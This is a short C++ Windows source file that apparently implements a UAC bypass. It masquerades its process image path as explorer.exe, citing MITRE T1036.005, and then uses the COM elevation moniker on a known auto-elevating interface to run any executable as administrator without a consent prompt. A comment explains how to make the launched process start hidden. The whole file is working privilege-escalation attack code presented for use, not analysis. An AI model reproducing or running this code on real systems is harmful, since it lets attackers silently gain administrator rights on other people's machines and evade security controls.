#include <windows.h>
#include <winternl.h>

static PPEB Peb = (PPEB)(*(uintptr_t*)((BYTE*)__readgsqword(0x30) + 0x60));

static void MyWcsCpy(wchar_t* dest, size_t destSize, const wchar_t* src) {
    size_t i = 0;
    while (i < destSize - 1 && src[i] != L'\0') {
        dest[i] = src[i];
        i++;
    }
    dest[i] = L'\0';
}

//usage: executable_path working_dir arguments 
int wmain(int argc, wchar_t* argv[])
{
    const wchar_t* lpFile = argv[1];
    const wchar_t* lpDirectory = (argc > 2) ? argv[2] : nullptr;
    const wchar_t* lpParameters = (argc > 3) ? argv[3] : nullptr;

    // MITRE ATT&CK T1036.005 Masquerading: Match Legitimate Name or Location
    MyWcsCpy(Peb->ProcessParameters->ImagePathName.Buffer, Peb->ProcessParameters->ImagePathName.MaximumLength / sizeof(WCHAR), L"C:/Windows/explorer.exe");

    CoInitialize(nullptr);
    IUnknown* p = nullptr;
    BIND_OPTS3 b = { sizeof(b) };
    b.dwClassContext = CLSCTX_LOCAL_SERVER;
    IID iid;
    IIDFromString(L"{6EDD6D74-C007-4E75-B76A-E5740995E24C}", &iid);

    if (SUCCEEDED(CoGetObject(L"Elevation:Administrator!new:{3E5FC7F9-9A51-4367-9063-A120244FBEC7}", (BIND_OPTS*)&b, iid, (void**)&p)))
    {
        auto shellExecute = (HRESULT(__stdcall*)(IUnknown*, LPCWSTR, LPCWSTR, LPCWSTR, ULONG, ULONG))(*(void***)p)[9];
        shellExecute(p, lpFile, lpParameters, lpDirectory, 0, 5); // use 0 instead of 5 if you want to make it start hidden
        p->Release();
    }

    CoUninitialize();
    return 0;
}
